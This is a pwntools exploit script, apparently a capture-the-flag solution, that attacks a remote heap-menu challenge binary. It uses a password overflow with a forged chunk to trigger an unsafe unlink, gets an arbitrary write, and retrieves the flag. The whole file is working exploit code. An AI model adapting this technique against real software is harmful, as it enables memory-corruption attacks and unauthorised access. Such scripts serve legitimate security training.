#!/usr/bin/env python3
from pwn import *


# r = process('./agenthacker')
r = remote('140.113.207.245', 30175)


# 輔助函式：根據選單互動
def open_session():
    r.sendlineafter(b'> ', b'1')

def input_password(idx, data):
    r.sendlineafter(b'> ', b'2')
    r.sendlineafter(b'> ', str(idx).encode())
    r.sendafter(b'> ', data)

def modify_password(idx, pos, value):
    r.sendlineafter(b'> ', b'3')
    log.info("sent menu 3")

    r.sendlineafter(b'> ', str(idx).encode())
    log.info("sent session id")

    r.sendlineafter(b'> ', f'{pos} {value}'.encode())
    log.info(f"sent pos/value: {pos} {value}")

def close_session(idx):
    r.sendlineafter(b'> ', b'4')
    r.sendlineafter(b'> ', str(idx).encode())

def login(idx):
    r.sendlineafter(b'> ', b'5')
    r.sendlineafter(b'> ', str(idx).encode())

# 始化連續區塊
open_session() # Session 0
open_session() # Session 1
open_session() # Session 2 (防合併隔離帶)

log.info("已開啟 3 個 Session，準備進行溢出攻擊")



# Fake Chunk 並引發溢出
target_addr = 0x4ceb20      # sessions
password_addr = 0x4cdb20    # password


fake_chunk_size = 0x1000

fake_chunk = (
    p64(0) +
    p64(fake_chunk_size | 1) +      # 0x1001
    p64(target_addr - 0x18) +       # FD
    p64(target_addr - 0x10) +       # BK
    p64(0) +                        # fd_nextsize
    p64(0)                          # bk_nextsize
)

padding = b'A' * (fake_chunk_size - len(fake_chunk))

overflow_prev_size = p64(fake_chunk_size)  # 0x1000
overflow_size      = p64(0x1010)           # session1 原本 size 清掉 PREV_INUSE

payload = (
    fake_chunk +
    padding +
    overflow_prev_size +
    overflow_size +
    b'\n'
)

input_password(0, payload)

log.info("已送出 Payload，準備觸發 Unlink")


close_session(1) 


# 此時 sessions[0] 的指標應該已經被改寫為 (target_addr - 0x18)

# 階段 4：任意寫入與登入
# 因為 sessions[0] 的位址變了，利用 Modify 指令進行任意改寫
# 計算相對偏移量 (pos)，將 password 真正的目標值寫入

log.info("已觸發 Unlink，準備修改 Session 0 的指標")
# 成功後呼叫 login(0)
modify_password(0, 3, 0x4cdb20)
log.info("已修改 Session 0 的指標，準備登入")


login(0)

r.recvuntil(b'FLAG{')
flag = b'FLAG{' + r.recvuntil(b'}')
print(flag.decode())